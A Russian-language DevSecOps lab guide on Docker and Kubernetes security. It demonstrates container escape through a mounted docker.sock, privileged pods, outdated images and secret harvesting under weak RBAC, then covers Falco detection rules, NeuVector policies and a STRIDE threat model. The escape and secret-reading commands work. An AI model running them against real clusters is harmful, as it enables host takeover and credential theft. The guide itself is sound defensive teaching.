# DevSecOps
# Kubernetes & Docker Security Lab

> Практический гайд по моделированию атак и защите от «побегов» из контейнеров с использованием Docker и kind-кластера.  


---

## Подготовка окружения

### Установка kind
```bash
# Установка kind (Linux)
curl -Lo ./kind https://kind.sigs.k8s.io/dl/v0.22.0/kind-linux-amd64
chmod +x ./kind && mv ./kind /usr/local/bin/

# Создание кластера
kind create cluster --name sec-lab
```

### Проверка
```bash
kubectl cluster-info --context kind-sec-lab
```

---

##  Лабораторные атаки

### 1. Побег через Docker socket
Запустим контейнер с `docker.sock`:
```bash
docker run -v /var/run/docker.sock:/var/run/docker.sock -it alpine sh
```

Внутри контейнера:
```bash
apk add docker-cli
docker run --privileged -v /:/host alpine chroot /host sh
```
 теперь злоумышленник внутри **хоста**.

---

### 2. Привилегированный контейнер в Kubernetes
Создадим `bad-pod.yaml`:
```yaml
apiVersion: v1
kind: Pod
metadata:
  name: bad-pod
spec:
  containers:
  - name: attacker
    image: alpine
    command: ["sh", "-c", "sleep infinity"]
    securityContext:
      privileged: true
```

Применим:
```bash
kubectl apply -f bad-pod.yaml
```

внутри пода можно монтировать `/proc`, загружать модули ядра и эскалировать права.

---

### 3. Использование уязвимого образа
Создадим `vuln-pod.yaml`:
```yaml
apiVersion: v1
kind: Pod
metadata:
  name: vuln-pod
spec:
  containers:
  - name: web
    image: alpine:3.10
    command: ["sh", "-c", "sleep infinity"]
```

Применим:
```bash
kubectl apply -f vuln-pod.yaml
```

 `alpine:3.10` содержит CVE  злоумышленник может эксплуатировать библиотеки musl/OpenSSL.

---

### 4. Эскалация через RBAC
Запустим под с `default` SA:
```bash
kubectl run attacker --rm -it --image=bitnami/kubectl
```

Внутри контейнера:
```bash
kubectl get secrets --all-namespaces
```

 при слабом RBAC злоумышленник может украсть токены и управлять кластером.

---

## 🛡 Настройка защиты

### Установка Falco
```bash
helm repo add falcosecurity https://falcosecurity.github.io/charts
helm repo update
helm install falco falcosecurity/falco --namespace falco --create-namespace
```

Проверка:
```bash
kubectl logs -n falco -l app.kubernetes.io/name=falco
```

#### Примеры правил Falco

1. **Доступ к docker.sock**
```yaml
- rule: Docker socket access
  desc: Detect attempts to access docker.sock
  condition: evt.type=open and fd.name=/var/run/docker.sock
  output: "Container tried to access docker.sock (user=%user.name cmd=%proc.cmdline)"
  priority: CRITICAL
```

2. **Подозрительный доступ к K8s API**
```yaml
- rule: K8s suspicious API access
  desc: Detect suspicious k8s API access
  condition: k8s.audit and k8s.audit.user.name = "system:serviceaccount:default:default"
  output: "Suspicious k8s API call from default SA (verb=%k8s.audit.verb)"
  priority: WARNING
```

---

### Установка NeuVector
```bash
helm repo add neuvector https://neuvector.github.io/neuvector-helm/
helm repo update
helm install neuvector neuvector/core --namespace neuvector --create-namespace
```

После деплоя:
- Открыть UI (порт-форвардинг или ingress).  
- Включить **Policy Mode = Protect**.  
- Включить **Image Scanning** (Trivy внутри NeuVector).  
- Включить правило **Block privileged containers**.  

---

## Threat Modeling (STRIDE)

| Asset              | Threat                                   | Mitigation                          |
|--------------------|------------------------------------------|-------------------------------------|
| Docker socket      | Побег на хост через `docker.sock`        | Не монтировать сокет, Falco правило |
| Kubernetes API     | Захват ServiceAccount с правами admin    | RBAC least privilege, Falco audit   |
| Контейнерные образы| Supply-chain атаки, CVE                  | DOCKER_CONTENT_TRUST, NeuVector scan|
| Runtime (runc)     | Уязвимости ядра и контейнерного рантайма | Обновления, seccomp, Falco syscalls |

---

## Резюме
- **Атаки**: `docker.sock`, привилегированные поды, уязвимые образы, RBAC-эскалация.  
- **Защита**: минимизация привилегий, подписанные образы, PodSecurityAdmission, RBAC, обновления.  
- **Мониторинг**: Falco (runtime события), NeuVector (сеть, образы, блокировки).  
- **Threat modeling**: STRIDE для выявления уязвимостей ещё до запуска.  

